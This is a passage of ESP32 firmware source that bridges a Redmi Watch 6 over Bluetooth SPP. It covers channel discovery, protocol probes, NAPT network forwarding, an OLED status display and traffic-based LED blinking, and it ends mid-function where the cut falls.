// 配网模式状态：true 时板子处于 SoftAP 配网模式（HTTP 服务器从 AP 提供服务）。
bool gSetupMode = false;
// HTTP 服务器是否已启动（配网模式或 STA 连接后都会置位）。
bool gServerStarted = false;
int maxTokens = 512;
volatile bool gWatchBridgeRunning = false;
volatile bool gWatchBridgeStopRequested = false;
TaskHandle_t gWatchBridgeTask = nullptr;
TaskHandle_t gWatchAsrTask = nullptr;
SemaphoreHandle_t gBridgeStateMutex = nullptr;
char gLastAsrTranscript[768]{};
char gLastAsrError[192]{};
char gLastAiAnswer[768]{};
char gWatchBridgeState[64] = "idle";
char gXiaoAiLastPartial[768]{};
char gXiaoAiFinalPacketPath[48]{};
char gXiaoAiFinalWavPath[48]{};

struct AsrResultMessage {
  bool ok = false;
  bool finalResult = false;
  uint32_t sessionId = 0;
  char text[768]{};
  char error[192]{};
};
static QueueHandle_t gAsrResultQueue = nullptr;
static volatile bool gXiaoAiStartPending = false;

struct AsrJobContext {
  bool finalResult = false;
  uint32_t sessionId = 0;
  char packetPath[48]{};
  char wavPath[48]{};
};

struct WatchConversationTurn {
  char user[384]{};
  char assistant[768]{};
};
constexpr size_t kWatchContextTurns = 3;
WatchConversationTurn gWatchContext[kWatchContextTurns];
size_t gWatchContextCount = 0;
size_t gWatchContextNext = 0;
uint32_t gWatchContextLastMs = 0;

bool scheduleWatchAsrJob(const char* packetPath, const char* wavPath, bool finalResult, uint32_t sessionId);
bool parseWatchAddress(const String& value, uint8_t output[6]);
void authenticateWatchSpp(String target, String secretText);
void setWatchBridgeState(const char* state);
bool sendEncryptedWatchPb(uint8_t& sequence, const uint8_t key[16], const uint8_t* pb, size_t pbLength);
bool ensureScratchBuffers();
bool ensureAppScratchBuffers();
void connectWifi();
void enterSetupMode();
void setupTriggerPins();
bool setupTriggered();
constexpr size_t kFetchTraceEntries = 8;
String fetchTrace[kFetchTraceEntries];
size_t fetchTraceNext = 0;
size_t fetchTraceCount = 0;

void logWatchSppEvent(esp_spp_cb_event_t event, esp_spp_cb_param_t* param) {
  if (!param) return;
  switch (event) {
    case ESP_SPP_INIT_EVT:
      Serial.printf("WATCH_SPP_EVENT INIT status=%d\n", static_cast<int>(param->init.status));
      break;
    case ESP_SPP_DISCOVERY_COMP_EVT:
      Serial.printf("WATCH_SPP_EVENT DISCOVERY status=%d channels=%u",
                    static_cast<int>(param->disc_comp.status),
                    static_cast<unsigned>(param->disc_comp.scn_num));
      for (uint8_t index = 0; index < param->disc_comp.scn_num && index < ESP_SPP_MAX_SCN; ++index) {
        Serial.printf(" scn%u=%u", static_cast<unsigned>(index),
                      static_cast<unsigned>(param->disc_comp.scn[index]));
      }
      Serial.println();
      break;
    case ESP_SPP_CL_INIT_EVT:
      Serial.printf("WATCH_SPP_EVENT CL_INIT status=%d handle=%lu sec_id=%u use_co=%u\n",
                    static_cast<int>(param->cl_init.status),
                    static_cast<unsigned long>(param->cl_init.handle),
                    static_cast<unsigned>(param->cl_init.sec_id),
                    param->cl_init.use_co ? 1u : 0u);
      break;
    case ESP_SPP_OPEN_EVT:
      Serial.printf("WATCH_SPP_EVENT OPEN status=%d handle=%lu\n",
                    static_cast<int>(param->open.status),
                    static_cast<unsigned long>(param->open.handle));
      break;
    case ESP_SPP_CLOSE_EVT:
      Serial.printf("WATCH_SPP_EVENT CLOSE status=%d handle=%lu async=%u\n",
                    static_cast<int>(param->close.status),
                    static_cast<unsigned long>(param->close.handle),
                    param->close.async ? 1u : 0u);
      break;
    default:
      break;
  }
}

String cleanBase(String s) {
  s.trim();
  while (s.endsWith("/")) s.remove(s.length() - 1);
  return s;
}

bool beginWatchBluetooth(const char* localName) {
  if (!watchBt.begin(localName, true)) return false;
  watchBt.register_callback(logWatchSppEvent);
  if (!watchRxQueue) watchRxQueue = xQueueCreate(kWatchRxQueueBytes, sizeof(uint8_t));
  if (!watchRxQueue) {
    watchBt.end();
    return false;
  }
  xQueueReset(watchRxQueue);
  watchRxDroppedBytes = 0;
  gSppRxBuffered = 0;
  gSppRxResyncBytes = 0;
  gSppRxCrcFailures = 0;
  gSppRxOversizeHeaders = 0;
  gSppRxPartialTimeouts = 0;
  watchBt.onData([](const uint8_t* data, size_t length) {
    gWatchRxBytes += length;  // 流量统计
    if (!watchRxQueue) return;
    for (size_t index = 0; index < length; ++index) {
      if (xQueueSend(watchRxQueue, data + index, 0) != pdTRUE) {
        watchRxDroppedBytes += static_cast<uint32_t>(length - index);
        break;
      }
    }
  });
  return true;
}

void clearWatchSdpCache(const char* reason) {
  gWatchResolvedSppChannel = 0;
  gWatchSdpResolvedMs = 0;
  gWatchSdpAddress[0] = '\0';
  snprintf(gWatchSdpSource, sizeof(gWatchSdpSource), "%s", reason ? reason : "cleared");
}

bool watchSdpCacheValid(const String& addressText) {
  return gWatchSdpResolvedMs != 0 &&
         millis() - gWatchSdpResolvedMs < kWatchSdpCacheMs &&
         addressText.equalsIgnoreCase(gWatchSdpAddress);
}

int resolveWatchSppChannel(uint8_t address[6], const char* purpose) {
  BTAddress remoteAddress(address);
  const String addressText = remoteAddress.toString(true);
  if (watchSdpCacheValid(addressText) && gWatchResolvedSppChannel > 0) {
    Serial.printf("WATCH_SDP_CACHE_HIT purpose=%s address=%s channel=%d source=%s age_ms=%lu\n",
                  purpose ? purpose : "unknown", addressText.c_str(), gWatchResolvedSppChannel,
                  gWatchSdpSource, static_cast<unsigned long>(millis() - gWatchSdpResolvedMs));
    return gWatchResolvedSppChannel;
  }

  Serial.printf("WATCH_SDP_QUERY_START purpose=%s address=%s preferred=%d\n",
                purpose ? purpose : "unknown", addressText.c_str(), kWatchObservedSppChannel);
  std::map<int, std::string> channels = watchBt.getChannels(remoteAddress);
  int selected = 0;
  for (const auto& entry : channels) {
    Serial.printf("WATCH_SDP_SERVICE channel=%d name=%s\n",
                  entry.first, entry.second.empty() ? "<unnamed>" : entry.second.c_str());
    if (entry.first == kWatchObservedSppChannel) selected = entry.first;
  }
  if (selected == 0 && !channels.empty()) selected = channels.begin()->first;

  snprintf(gWatchSdpAddress, sizeof(gWatchSdpAddress), "%s", addressText.c_str());
  gWatchSdpResolvedMs = millis();
  if (selected > 0) {
    gWatchResolvedSppChannel = selected;
    snprintf(gWatchSdpSource, sizeof(gWatchSdpSource), "%s",
             selected == kWatchObservedSppChannel ? "sdp_preferred5" : "sdp_first");
    Serial.printf("WATCH_SDP_QUERY_OK address=%s services=%u selected=%d source=%s\n",
                  addressText.c_str(), static_cast<unsigned>(channels.size()), selected, gWatchSdpSource);
    return selected;
  }

  // The current Redmi Watch 6 captures consistently use RFCOMM server channel 5.
  // If SDP temporarily fails, use that observed channel before falling back to
  // BluetoothSerial channel=0 auto-detection.
  gWatchResolvedSppChannel = kWatchObservedSppChannel;
  snprintf(gWatchSdpSource, sizeof(gWatchSdpSource), "capture_fallback5");
  Serial.printf("WATCH_SDP_QUERY_EMPTY address=%s fallback=%d\n",
                addressText.c_str(), kWatchObservedSppChannel);
  return kWatchObservedSppChannel;
}

bool connectWatchWithSdp(uint8_t address[6], const char* purpose) {
  const int resolved = resolveWatchSppChannel(address, purpose);
  int candidates[3] = {resolved, kWatchObservedSppChannel, 0};
  int attempted[3] = {-1, -1, -1};
  size_t attemptedCount = 0;

  for (int candidate : candidates) {
    bool duplicate = false;
    for (size_t i = 0; i < attemptedCount; ++i) {
      if (attempted[i] == candidate) { duplicate = true; break; }
    }
    if (duplicate) continue;
    attempted[attemptedCount++] = candidate;

    Serial.printf("WATCH_SDP_CONNECT_TRY purpose=%s channel=%d source=%s\n",
                  purpose ? purpose : "unknown", candidate,
                  candidate == resolved ? gWatchSdpSource :
                  (candidate == kWatchObservedSppChannel ? "fallback5" : "arduino_auto"));
    if (watchBt.connect(address, candidate, ESP_SPP_SEC_NONE, ESP_SPP_ROLE_MASTER)) {
      if (candidate > 0) {
        gWatchResolvedSppChannel = candidate;
        gWatchSdpResolvedMs = millis();
        BTAddress remoteAddress(address);
        const String addressText = remoteAddress.toString(true);
        snprintf(gWatchSdpAddress, sizeof(gWatchSdpAddress), "%s", addressText.c_str());
        if (candidate != resolved) snprintf(gWatchSdpSource, sizeof(gWatchSdpSource), "connect_fallback");
      }
      Serial.printf("WATCH_SDP_CONNECT_OK purpose=%s channel=%d\n",
                    purpose ? purpose : "unknown", candidate);
      return true;
    }
    Serial.printf("WATCH_SDP_CONNECT_FAIL purpose=%s channel=%d\n",
                  purpose ? purpose : "unknown", candidate);
    delay(120);
  }

  clearWatchSdpCache("connect_failed");
  return false;
}

void probeWatchSdp(String target) {
  target.trim();
  target.toUpperCase();
  uint8_t address[6];
  if (!parseWatchAddress(target, address)) {
    Serial.println("WATCH_SDP_INVALID_ADDRESS");
    return;
  }
  if (!beginWatchBluetooth(kBtLocalName)) {
    Serial.println("WATCH_SDP_BT_INIT_FAILED");
    return;
  }
  clearWatchSdpCache("manual_probe");
  const int channel = resolveWatchSppChannel(address, "manual_probe");
  Serial.printf("WATCH_SDP_RESULT address=%s selected_channel=%d source=%s\n",
                target.c_str(), channel, gWatchSdpSource);
  watchBt.end();
}

int watchRxAvailable() {
  return watchRxQueue ? static_cast<int>(uxQueueMessagesWaiting(watchRxQueue)) : 0;
}

int readWatchByte() {
  uint8_t value = 0;
  return watchRxQueue && xQueueReceive(watchRxQueue, &value, 0) == pdTRUE ? value : -1;
}

String readConfigString(const char* key, const char* fallback) {
  return prefs.isKey(key) ? prefs.getString(key) : String(fallback);
}

bool validWatchAddress(const String& value) {
  if (value.length() != 17) return false;
  for (size_t i = 0; i < value.length(); ++i) {
    if ((i + 1) % 3 == 0) {
      if (value[i] != ':') return false;
    } else if (!isxdigit(static_cast<unsigned char>(value[i]))) {
      return false;
    }
  }
  return true;
}

uint8_t hexNibble(char c) {
  if (c >= '0' && c <= '9') return static_cast<uint8_t>(c - '0');
  if (c >= 'A' && c <= 'F') return static_cast<uint8_t>(c - 'A' + 10);
  return static_cast<uint8_t>(c - 'a' + 10);
}

bool parseWatchAddress(const String& value, uint8_t output[6]) {
  if (!validWatchAddress(value)) return false;
  for (size_t i = 0; i < 6; ++i) {
    size_t offset = i * 3;
    output[i] = static_cast<uint8_t>((hexNibble(value[offset]) << 4) | hexNibble(value[offset + 1]));
  }
  return true;
}

String serialSafeName(const std::string& value) {
  String safe;
  for (char c : value) {
    if (safe.length() >= 48) break;
    safe += (c >= 0x20 && c <= 0x7e) ? c : '_';
  }
  return safe.isEmpty() ? "unnamed" : safe;
}

static void setupBluetoothScanTask(void*) {
  memset(gSetupBluetoothResults, 0, sizeof(gSetupBluetoothResults));
  gSetupBluetoothResultCount = 0;
  gSetupBluetoothScanFailed = false;

  if (!gSetupMode || !beginWatchBluetooth("Vela-Setup-Scan")) {
    gSetupBluetoothScanFailed = true;
  } else {
    BTScanResults* results = watchBt.discover(kSetupBluetoothScanMs);
    if (!results) {
      gSetupBluetoothScanFailed = true;
    } else {
      for (int i = 0; i < results->getCount() &&
                      gSetupBluetoothResultCount < kSetupBluetoothScanMaxResults; ++i) {
        BTAdvertisedDevice* device = results->getDevice(i);
        if (!device) continue;
        SetupBluetoothDevice& target =
            gSetupBluetoothResults[gSetupBluetoothResultCount];
        const String name = serialSafeName(device->getName());
        String address = String(device->getAddress().toString().c_str());
        address.toUpperCase();
        snprintf(target.name, sizeof(target.name), "%s", name.c_str());
        snprintf(target.address, sizeof(target.address), "%s", address.c_str());
        target.rssi = device->getRSSI();
        target.cod = static_cast<uint32_t>(device->getCOD());
        ++gSetupBluetoothResultCount;
      }
      watchBt.discoverClear();
    }
    watchBt.end();
  }

  gSetupBluetoothScanReady = true;
  gSetupBluetoothScanRunning = false;
  Serial.printf("SETUP_BT_SCAN_COMPLETE ok=%s devices=%u\n",
                gSetupBluetoothScanFailed ? "false" : "true",
                static_cast<unsigned>(gSetupBluetoothResultCount));
  vTaskDelete(nullptr);
}

bool startSetupBluetoothScan() {
  if (!gSetupMode || gSetupBluetoothScanRunning || gWatchBridgeRunning) return false;
  gSetupBluetoothScanReady = false;
  gSetupBluetoothScanFailed = false;
  gSetupBluetoothScanRunning = true;
  const BaseType_t created = xTaskCreatePinnedToCore(
      setupBluetoothScanTask, "setup_bt_scan", 6144, nullptr, 1, nullptr, 1);
  if (created == pdPASS) return true;
  gSetupBluetoothScanRunning = false;
  gSetupBluetoothScanFailed = true;
  gSetupBluetoothScanReady = true;
  return false;
}

void probeWatchClassic(String target) {
  target.trim();
  target.toUpperCase();
  if (!validWatchAddress(target)) {
    Serial.println("WATCH_PROBE_INVALID_ADDRESS");
    return;
  }
  if (!beginWatchBluetooth(kBtLocalName)) {
    Serial.println("WATCH_PROBE_BT_INIT_FAILED");
    return;
  }

  Serial.println("WATCH_PROBE_SCAN_STARTED transport=classic");
  bool found = false;
  BTScanResults* results = watchBt.discover(kWatchScanSeconds * 1000);
  if (results) {
    for (int i = 0; i < results->getCount(); ++i) {
      BTAdvertisedDevice* device = results->getDevice(i);
      if (!device) continue;
      String address = String(device->getAddress().toString().c_str());
      address.toUpperCase();
      if (address != target) continue;
      found = true;
      String name = serialSafeName(device->getName());
      Serial.printf("WATCH_PROBE_FOUND transport=classic name=%s rssi=%d cod=0x%06lx\n",
                    name.c_str(), device->getRSSI(), static_cast<unsigned long>(device->getCOD()));
      break;
    }
    watchBt.discoverClear();
  }
  watchBt.end();
  Serial.println(found ? "WATCH_PROBE_COMPLETE found=true" : "WATCH_PROBE_COMPLETE found=false");
}

void connectWatchSpp(String target) {
  target.trim();
  target.toUpperCase();
  uint8_t address[6];
  if (!parseWatchAddress(target, address)) {
    Serial.println("WATCH_SPP_INVALID_ADDRESS");
    return;
  }
  if (!beginWatchBluetooth(kBtLocalName)) {
    Serial.println("WATCH_SPP_BT_INIT_FAILED");
    return;
  }

  Serial.println("WATCH_SPP_CONNECT_STARTED security=none");
  const bool connected = connectWatchWithSdp(address, "connect_probe");
  if (connected) {
    Serial.println("WATCH_SPP_CONNECT_OK");
    watchBt.disconnect();
  } else {
    Serial.println("WATCH_SPP_CONNECT_FAILED");
  }
  watchBt.end();
}

void connectWatchSppChannel(String target, int channel) {
  target.trim();
  target.toUpperCase();
  uint8_t address[6];
  if (!parseWatchAddress(target, address) || channel < 1 || channel > 30) {
    Serial.println("WATCH_SPP_CHANNEL_INVALID_INPUT");
    return;
  }
  if (!beginWatchBluetooth(kBtLocalName)) {
    Serial.println("WATCH_SPP_CHANNEL_BT_INIT_FAILED");
    return;
  }

  Serial.printf("WATCH_SPP_CHANNEL_CONNECT_STARTED channel=%d security=none\n", channel);
  const bool connected = watchBt.connect(address, channel, ESP_SPP_SEC_NONE, ESP_SPP_ROLE_MASTER);
  Serial.println(connected ? "WATCH_SPP_CHANNEL_CONNECT_OK" : "WATCH_SPP_CHANNEL_CONNECT_FAILED");
  if (connected) watchBt.disconnect();
  delay(250);
  watchBt.end();
}

String hexBytes(const uint8_t* value, size_t length) {
  static constexpr char kHex[] = "0123456789ABCDEF";
  String result;
  result.reserve(length * 2);
  for (size_t i = 0; i < length; ++i) {
    result += kHex[(value[i] >> 4) & 0x0f];
    result += kHex[value[i] & 0x0f];
  }
  return result;
}

void logWatchResponse(const char* label) {
  uint8_t response[256];
  size_t responseLength = 0;
  const uint32_t startedAt = millis();
  while (millis() - startedAt < kWatchVersionResponseTimeoutMs && responseLength < sizeof(response)) {
    while (watchRxAvailable() > 0 && responseLength < sizeof(response)) {
      const int next = readWatchByte();
      if (next >= 0) response[responseLength++] = static_cast<uint8_t>(next);
    }
    delay(5);
  }
  if (responseLength > 0) {
    Serial.printf("%s bytes=%u hex=%s\\n", label, static_cast<unsigned>(responseLength), hexBytes(response, responseLength).c_str());
  } else {
    Serial.printf("%s_TIMEOUT\\n", label);
  }
}

void probeWatchSppVersion(String target) {
  target.trim();
  target.toUpperCase();
  uint8_t address[6];
  if (!parseWatchAddress(target, address)) {
    Serial.println("WATCH_VERSION_INVALID_ADDRESS");
    return;
  }
  if (!beginWatchBluetooth(kBtLocalName)) {
    Serial.println("WATCH_VERSION_BT_INIT_FAILED");
    return;
  }

  Serial.println("WATCH_VERSION_CONNECT_STARTED security=none");
  const bool connected = connectWatchWithSdp(address, "version_probe");
  if (!connected) {
    Serial.println("WATCH_VERSION_CONNECT_FAILED");
    watchBt.end();
    return;
  }

  Serial.println("WATCH_VERSION_REQUEST_SENT protocol=sppv1_plaintext");
  watchBt.write(kSppV1VersionRequest, sizeof(kSppV1VersionRequest));
  logWatchResponse("WATCH_VERSION_RESPONSE");
  watchBt.disconnect();
  watchBt.end();
}

void probeWatchSppSession(String target) {
  target.trim();
  target.toUpperCase();
  uint8_t address[6];
  if (!parseWatchAddress(target, address)) {
    Serial.println("WATCH_SESSION_INVALID_ADDRESS");
    return;
  }
  if (!beginWatchBluetooth(kBtLocalName)) {
    Serial.println("WATCH_SESSION_BT_INIT_FAILED");
    return;
  }
  Serial.println("WATCH_SESSION_CONNECT_STARTED security=none");
  if (!connectWatchWithSdp(address, "session_probe")) {
    Serial.println("WATCH_SESSION_CONNECT_FAILED");
    watchBt.end();
    return;
  }
  Serial.println("WATCH_SESSION_REQUEST_SENT protocol=sppv2_plaintext");
  watchBt.write(kSppV2SessionStartRequest, sizeof(kSppV2SessionStartRequest));
  logWatchResponse("WATCH_SESSION_RESPONSE");
  watchBt.disconnect();
  watchBt.end();
}

constexpr size_t kSppV2PayloadMax = 4096;
constexpr size_t kSppWriteChunkBytes = 16;

struct SppV2Frame {
  uint8_t type = 0;
  uint8_t sequence = 0;
  uint8_t payload[kSppV2PayloadMax]{};
  size_t payloadLength = 0;
};

// Memory optimization: every SPP receive path already shares the same
// BluetoothSerial connection, byte queue and gSppRxFrame assembler.
// Keep a single decoded 4 KiB frame workspace instead of one per helper.
static SppV2Frame gSharedSppFrame;

// Large protocol workspaces live on the heap to keep static DRAM usage
// within the ESP32 default .bss/.data region (the firmware previously
// overflowed dram0_0_seg by ~24 KB). Allocated in setup().
static uint8_t* gSppTxFrame = nullptr;
static uint8_t* gSppRxFrame = nullptr;
static uint8_t* gQuickAppMessageScratch = nullptr;
static uint8_t* gQuickAppThirdpartyScratch = nullptr;
static uint8_t* gEncryptedPayloadScratch = nullptr;
static uint8_t* gRawCommandPayloadScratch = nullptr;
static bool gWatchRawTraceEnabled = false;
constexpr size_t kWatchNetworkMtu = 1520; // Official round-3 trace carries IPv4 packets up to 1518 B.
constexpr size_t kWatchNetworkPacketMax = 1600;
constexpr UBaseType_t kWatchNetworkTxQueueDepth = 4;
struct WatchNetworkPacket {
  uint16_t length = 0;
  uint8_t bytes[kWatchNetworkPacketMax]{};
};
static struct netif* gWatchNetworkNetif = nullptr;
static QueueHandle_t gWatchNetworkTxQueue = nullptr;
static SemaphoreHandle_t gWatchNetworkInitDone = nullptr;
static WatchNetworkPacket* gWatchNetworkTxEnqueueScratch = nullptr;
static WatchNetworkPacket* gWatchNetworkTxDrainScratch = nullptr;
static bool gWatchNetworkReady = false;
static volatile uint32_t gWatchNetworkRxPackets = 0;
static volatile uint32_t gWatchNetworkTxPackets = 0;
static volatile uint32_t gWatchNetworkDroppedPackets = 0;
static volatile err_t gWatchNetworkInitResult = ERR_INPROGRESS;

// Wi-Fi is intentionally started only after the timing-critical Watch bootstrap.
// The old fork fired WiFi.begin() once and then never verified that a usable
// STA default route actually appeared. On a memory-tight WROOM, a failed or
// incomplete first Wi-Fi init therefore left DHCP working on the watch while
// every Internet packet had nowhere to go. Keep a tiny post-bootstrap uplink
// state machine: retry STA association and, once an IPv4 gateway exists, make
// that STA netif the default route and re-arm NAPT on the watch netif.
static volatile bool gWatchInternetRouteReady = false;
static volatile bool gWatchInternetRouteRepairPending = false;
static uint32_t gWatchLastWifiBeginMs = 0;
static uint32_t gWatchWifiRetryFailCount = 0;
static int gWatchLastWifiStatus = -999;

// ---------- OLED 渲染（状态变量均已在上方声明）----------

// 取一个简短、适合屏幕宽度的桥接状态文案。
const char* displayStateLabel(const char* state) {
  if (!state || !*state) return "idle";
  if (!strcmp(state, "connected")) return "CONNECTED";
  if (!strcmp(state, "connecting") || !strcmp(state, "starting")) return "connecting";
  if (!strcmp(state, "stopping")) return "stopping";
  if (!strcmp(state, "idle")) return "idle";
  if (!strcmp(state, "task_create_failed")) return "task FAIL";
  return state;  // 其它状态原样显示（已较短）
}

// 渲染一帧。无堆分配，所有文案为栈上/字面量。
void renderDisplay() {
  if (!gDisplayReady) return;
  // 加锁快照桥接状态，避免读到半更新字符串（不经过 String，无堆分配）。
  char stateSnap[sizeof(gWatchBridgeState)]{};
  if (gBridgeStateMutex && xSemaphoreTake(gBridgeStateMutex, pdMS_TO_TICKS(20)) == pdTRUE) {
    memcpy(stateSnap, gWatchBridgeState, sizeof(stateSnap));
    xSemaphoreGive(gBridgeStateMutex);
  } else {
    memcpy(stateSnap, gWatchBridgeState, sizeof(stateSnap));
  }

  // 每帧先清空 framebuffer，否则上一帧的旧像素会和新文字叠在一起造成花屏。
  display.clearBuffer();

  // 四行版式（全屏 128x64，6x10 字体，行间距约 16px）：
  //   IP:[IP地址]
  //   TX: n RX: n
  //   F-RAM: n KB
  //   I：(当前状态)
  display.setFont(u8g2_font_6x10_tr);
  const char* stateLabel = displayStateLabel(stateSnap);
  char buf[80];

  // 第 1 行：IP（配网模式显示 AP IP 192.168.4.1）
  // 直接从 IPAddress 的 4 个字节格式化，避免每次刷新都 new 一个 String ——
  // 那会在 BT 认证→启动 WiFi 的窗口里（loopTask 与桥接任务同在 core 1）
  // 反复申请/释放小块，把堆切碎，导致 esp_wifi_init 因最大连续块不足而 257。
  IPAddress ip = gSetupMode ? WiFi.softAPIP()
                            : (WiFi.status() == WL_CONNECTED ? WiFi.localIP() : IPAddress(0, 0, 0, 0));
  snprintf(buf, sizeof(buf), "IP %u.%u.%u.%u", ip[0], ip[1], ip[2], ip[3]);
  display.drawStr(2, 14, buf);

  // 第 2 行：网络包计数 TX/RX（NAPT 转发活跃度）
  snprintf(buf, sizeof(buf), "TX %lu RX %lu",
           static_cast<unsigned long>(gWatchNetworkTxPackets),
           static_cast<unsigned long>(gWatchNetworkRxPackets));
  display.drawStr(2, 30, buf);

  // 第 3 行：空闲 RAM
  snprintf(buf, sizeof(buf), "F-RAM %luKB",
           static_cast<unsigned long>(ESP.getFreeHeap() / 1024));
  display.drawStr(2, 46, buf);

  // 第 4 行：当前状态（配网/桥接状态），直接显示文本。
  if (gSetupMode) {
    snprintf(buf, sizeof(buf), "Setup connect AP");
  } else if (WiFi.status() != WL_CONNECTED) {
    snprintf(buf, sizeof(buf), "WiFi disc. %s", stateLabel);
  } else {
    snprintf(buf, sizeof(buf), "%s", stateLabel);
  }
  display.drawStr(2, 62, buf);

  display.sendBuffer();
}

void initDisplay() {
  // 指定 I2C 引脚后初始化 U8g2 硬件 I2C。
  Wire.begin(kOledSdaPin, kOledSclPin);

  // 先扫描 I2C 总线，把找到的设备地址打到串口，方便排查地址/接线。
  // 0x7B(8位读) 对应 7 位地址 0x3D；SSD1306 常见为 0x3C 或 0x3D。
  uint8_t found7 = 0;
  Serial.printf("DISPLAY_I2C_SCAN sda=%d scl=%d:", kOledSdaPin, kOledSclPin);
  for (uint8_t addr = 0x03; addr <= 0x77; ++addr) {
    Wire.beginTransmission(addr);
    if (Wire.endTransmission() == 0) {
      Serial.printf(" 0x%02X", addr);
      if (found7 == 0) found7 = addr;
    }
  }
  Serial.println();

  // 优先用配置地址，否则用扫描到的第一个地址。
  uint8_t addr7 = kOledI2cAddr;
  if (found7 == 0) {
    Serial.printf("DISPLAY_INIT_FAILED no I2C device on SDA=%d SCL=%d (check VCC/GND/SDA/SCL)\n",
                  kOledSdaPin, kOledSclPin);
    return;
  }
  if (found7 != kOledI2cAddr) {
    Serial.printf("DISPLAY_ADDR_OVERRIDE configured=0x%02X but using scanned=0x%02X\n",
                  kOledI2cAddr, found7);
    addr7 = found7;
  }

  display.setI2CAddress(addr7 << 1);
  if (display.begin()) {
    gDisplayReady = true;
    display.clearBuffer();
    display.setFont(u8g2_font_6x10_tr);
    display.drawStr(2, 30, "VelaGateway");
    display.drawStr(2, 46, "Init...");
    display.sendBuffer();
    Serial.printf("DISPLAY_READY addr=0x%02X\n", addr7);
  } else {
    Serial.printf("DISPLAY_INIT_FAILED SSD1306 not responding at 0x%02X (check module model)\n", addr7);
  }
}

// 状态 LED：按 WiFi/手表连接状态以不同模式闪烁。
//   WiFi+手表都连上  → 按网络流量速率动态闪烁（无流量则灭）
//   只连WiFi没连手表 → 亮3秒灭1秒循环
//   只连手表没连WiFi → 亮5秒灭2秒循环
//   都没连上         → 亮1秒灭1秒快闪
//   项目2模式        → 亮2秒灭1秒（固定不变）
// 流量越大，闪烁越快（亮和灭都越短）；无流量时LED熄灭。
// 关键修复：模式切换时重置所有状态，避免旧值泄漏；
//           首次采样窗口内实时检测流量并立即亮灯，避免2秒灭灯延迟。
void getTrafficLedTiming(uint32_t bps, uint32_t& onMs, uint32_t& offMs) {
  if (bps == 0) {
    onMs = 0; offMs = 0;  // 无流量：灭掉
  } else if (bps <= 10) {
    onMs = 3000; offMs = 2000;   // 1-10 b/s：亮3秒灭2秒
  } else if (bps <= 100) {
    onMs = 2000; offMs = 1500;  // 10-100 b/s：亮2秒灭1.5秒
  } else if (bps <= 500) {
    onMs = 1500; offMs = 1000;  // 100-500 b/s：亮1.5秒灭1秒
  } else if (bps <= 1024) {
    onMs = 1200; offMs = 1000;  // 500b-1kb/s：亮1.2秒灭1秒
  } else if (bps <= 10240) {
    onMs = 1000; offMs = 1000;  // 1kb-10kb/s：亮1秒灭1秒
  } else if (bps <= 102400) {
    onMs = 800; offMs = 900;    // 10kb-100kb/s：亮0.8秒灭0.9秒
  } else if (bps <= 204800) {
    onMs = 700; offMs = 900;    // 100kb-200kb/s：亮0.7秒灭0.9秒
  } else if (bps <= 512000) {
    onMs = 700; offMs = 900;   // 200kb-500kb/s：亮0.7秒灭0.9秒
  } else if (bps <= 1048576) {
    onMs = 500; offMs = 500;    // 500kb-1mb/s：亮0.5秒灭0.5秒
  } else if (bps <= 5242880) {
    onMs = 300; offMs = 300;    // 1mb-5mb/s：亮0.3秒灭0.3秒
  } else if (bps <= 10485760) {
    onMs = 200; offMs = 200;    // 5mb-10mb/s：亮0.2秒灭0.2秒
  } else {
    onMs = 100; offMs = 100;   // 10mb+：极快闪
  }
}

void serviceHeartbeatLed() {
  // 模式追踪：0=项目2, 1=流量模式(双连), 2=部分连接, -1=未初始化
  static int8_t sLastMode = -1;

  // 部分连接模式的独立计时状态（提升到函数作用域以便切换时重置）
  static uint32_t sPartialCycleStartMs = 0;
  static bool sPartialInOnPhase = true;
  static uint32_t sPartialOnMs = 0;
  static uint32_t sPartialOffMs = 0;

  // ===== 项目2模式：固定亮2秒灭1秒 =====
  if (gProject2Mode) {
    if (sLastMode != 0) {
      sLastMode = 0;
      gCurrentBps = 0;
      gTrafficSampleStartMs = 0;
      gTrafficSampleStartBytes = 0;
      gTrafficLedPhaseOnMs = 0;
      gTrafficLedPhaseOffMs = 0;
      gTrafficLedCycleStartMs = 0;
      gTrafficLedInOnPhase = true;
      sPartialCycleStartMs = 0;
      sPartialOnMs = 0;
      sPartialOffMs = 0;
      sPartialInOnPhase = true;
    }
    uint32_t cycle = millis() % 3000;
    bool on = (cycle < 2000);
    if (gLedOn != on) {
      gLedOn = on;
      digitalWrite(kHeartbeatLedPin, on ? HIGH : LOW);
    }
    return;
  }

  bool wifiOk = (WiFi.status() == WL_CONNECTED);
  bool watchOk = gWatchBridgeRunning;
  if (gSetupMode) { wifiOk = false; watchOk = false; }

  // ===== WiFi+手表都连上：根据流量动态闪烁 =====
  if (wifiOk && watchOk) {
    // 模式切换：重置全部状态，避免旧值泄漏
    if (sLastMode != 1) {
      sLastMode = 1;
      gCurrentBps = 0;
      gTrafficSampleStartMs = 0;
      gTrafficSampleStartBytes = 0;
      gTrafficLedPhaseOnMs = 0;
      gTrafficLedPhaseOffMs = 0;
      gTrafficLedCycleStartMs = 0;
      gTrafficLedInOnPhase = true;
      sPartialCycleStartMs = 0;
      sPartialOnMs = 0;
      sPartialOffMs = 0;
      sPartialInOnPhase = true;
    }

    uint32_t now = millis();

    // 初始化采样窗口
    if (gTrafficSampleStartMs == 0) {
      gTrafficSampleStartMs = now;
      gTrafficSampleStartBytes = gWatchRxBytes + gWatchTxBytes;
    }

    uint32_t totalNow = gWatchRxBytes + gWatchTxBytes;
    uint32_t sampleElapsed = now - gTrafficSampleStartMs;
    uint32_t bytesThisSample = totalNow - gTrafficSampleStartBytes;

    // 每2秒完成一次采样，更新bps
    if (sampleElapsed >= 2000) {
      gCurrentBps = (sampleElapsed > 0) ? (bytesThisSample * 1000 / sampleElapsed) : 0;
      gTrafficSampleStartMs = now;
      gTrafficSampleStartBytes = totalNow;
      bytesThisSample = 0;
      sampleElapsed = 0;
    }

    // 实时判断是否有流量：用已测bps + 当前窗口字节数双重判断
    bool hasTraffic = (gCurrentBps > 0) || (bytesThisSample > 0);

    if (!hasTraffic) {
      // 确实无流量：立即灭灯，重置相位
      if (gLedOn) {
        gLedOn = false;
        digitalWrite(kHeartbeatLedPin, LOW);
      }
      gTrafficLedPhaseOnMs = 0;
      gTrafficLedPhaseOffMs = 0;
      return;
    }

    // 有流量：确定闪烁参数
    // 若已有实测bps则用之；否则用当前窗口字节数估算（避免2秒灭灯延迟）
    uint32_t effectiveBps;
    if (gCurrentBps > 0) {
      effectiveBps = gCurrentBps;
    } else if (sampleElapsed > 0) {
      effectiveBps = bytesThisSample * 1000 / sampleElapsed;
      if (effectiveBps == 0) effectiveBps = 1;
    } else {
      effectiveBps = 1;
    }

    uint32_t newOnMs, newOffMs;
